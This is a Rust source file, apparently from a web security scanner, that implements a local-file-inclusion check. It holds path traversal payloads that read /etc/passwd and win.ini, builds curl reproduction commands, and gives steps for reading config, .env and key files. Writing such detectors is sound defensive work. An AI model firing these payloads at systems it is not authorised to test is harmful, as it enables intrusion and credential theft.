use super::*;

/// Parameter names commonly mapped to a file path on the server.
const LFI_PARAMS: &[&str] = &[
    "file", "filename", "path", "page", "template", "view", "include", "doc", "document",
    "download", "dir", "folder", "image", "img", "lang", "load", "read", "src", "source",
];

/// Traversal payloads paired with the file content that proves the server read
/// a file outside the web root. The marker strings are specific enough that a
/// normal page cannot hold them by accident.
const LFI_PAYLOADS: &[(&str, &str)] = &[
    ("../../../../../../etc/passwd", "root:x:0:0:"),
    ("....//....//....//....//etc/passwd", "root:x:0:0:"),
    (
        "..\\..\\..\\..\\..\\windows\\win.ini",
        "for 16-bit app support",
    ),
];

/// Local file inclusion / path traversal. A parameter that reaches a filesystem
/// read returns the target file's content, while a benign control value does
/// not; that difference is the falsifiable proof.
pub struct LfiCheck;

#[async_trait]
impl ExposureCheck for LfiCheck {
    async fn run(
        &self,
        context: &CheckContext<'_>,
        transport: &dyn Transport,
    ) -> Vec<CheckFinding> {
        let mut findings = Vec::new();
        let root_body = String::from_utf8_lossy(&context.root.body);
        for point in lfi_points(context) {
            let mut control_body: Option<String> = None;
            let mut control_url: Option<String> = None;
            for (payload, marker) in LFI_PAYLOADS {
                if root_body.contains(marker) {
                    continue;
                }
                let probe = Probe::from_point(&point, &urlencode(payload));
                let Ok(response) = probe_fetch(transport, context, &probe).await else {
                    continue;
                };
                if response.status != 200
                    || !String::from_utf8_lossy(&response.body).contains(marker)
                {
                    continue;
                }
                // Only a hit pays for the control request; a marker the control
                // returns too is a generic page, not a file read.
                if control_body.is_none() {
                    let control = Probe::from_point(&point, &urlencode("creed-lfi-control"));
                    let Ok(control_response) = probe_fetch(transport, context, &control).await
                    else {
                        continue;
                    };
                    control_url = Some(control.url);
                    control_body =
                        Some(String::from_utf8_lossy(&control_response.body).into_owned());
                }
                if control_body
                    .as_deref()
                    .is_some_and(|body| body.contains(marker))
                {
                    continue;
                }
                let mut detail = serde_json::json!({
                    "check": "lfi",
                    "param": point.param,
                    "payload": payload,
                    "marker": marker,
                    "method": probe.method.as_str(),
                    "url": probe.url,
                    "control_url": control_url,
                });
                if let Some(body) = &probe.body {
                    detail["body"] = serde_json::json!(body);
                }
                let curl = match &probe.body {
                    Some(body) => format!(
                        "curl -s -X {} --data '{}' '{}' | grep -o '{}'",
                        probe.method.as_str(),
                        body,
                        probe.url,
                        marker
                    ),
                    None => format!("curl -s '{}' | grep -o '{}'", probe.url, marker),
                };
                findings.push(
                    CheckFinding {
                        kind: FindingKind::Exposure,
                        severity: Severity::High,
                        confidence: Confidence::Confirmed,
                        title: format!("Local file inclusion via '{}' parameter", point.param),
                        url: probe.url.clone(),
                        detail,
                        validation: Some(ValidationResult::confirmed(
                            ValidationMethod::Structural,
                            "a traversal payload returned local file contents the control did not",
                        )),
                    }
                    .with_exploit(
                        Exploit::new(
                            "The parameter is used to read a server-side file; an attacker can read configuration, credentials, and SSH keys, and often pivot to code execution",
                            Proof::BodyContains {
                                marker: (*marker).to_string(),
                            },
                        )
                        .curl(curl)
                        .steps(&[
                            "Replace the parameter value with a relative path that climbs out of the web root",
                            "The response returns the contents of /etc/passwd or win.ini",
                            "Point the same parameter at application config, .env, or key files",
                        ]),
                    ),
                );
                break;
            }
        }
        findings
    }
}

fn lfi_points(context: &CheckContext<'_>) -> Vec<crate::domain::web::checks::InjectionPoint> {
    let mut points: Vec<_> = context
        .injection_points
        .iter()
        .filter(|point| LFI_PARAMS.contains(&point.param.to_ascii_lowercase().as_str()))
        .take(MAX_PROBE_POINTS)
        .cloned()
        .collect();
    if points.is_empty() {
        let base = context.base_url.trim_end_matches('/');
        for param in ["file", "path", "page", "template", "download"] {
            points.push(crate::domain::web::checks::InjectionPoint {
                url: format!(
                    "{}?{}={}",
                    base,
                    param,
                    crate::domain::web::checks::INJECTION_PLACEHOLDER
                ),
                param: param.to_string(),
                method: crate::domain::web::ports::HttpMethod::Get,
                body: None,
            });
        }
    }
    points
}
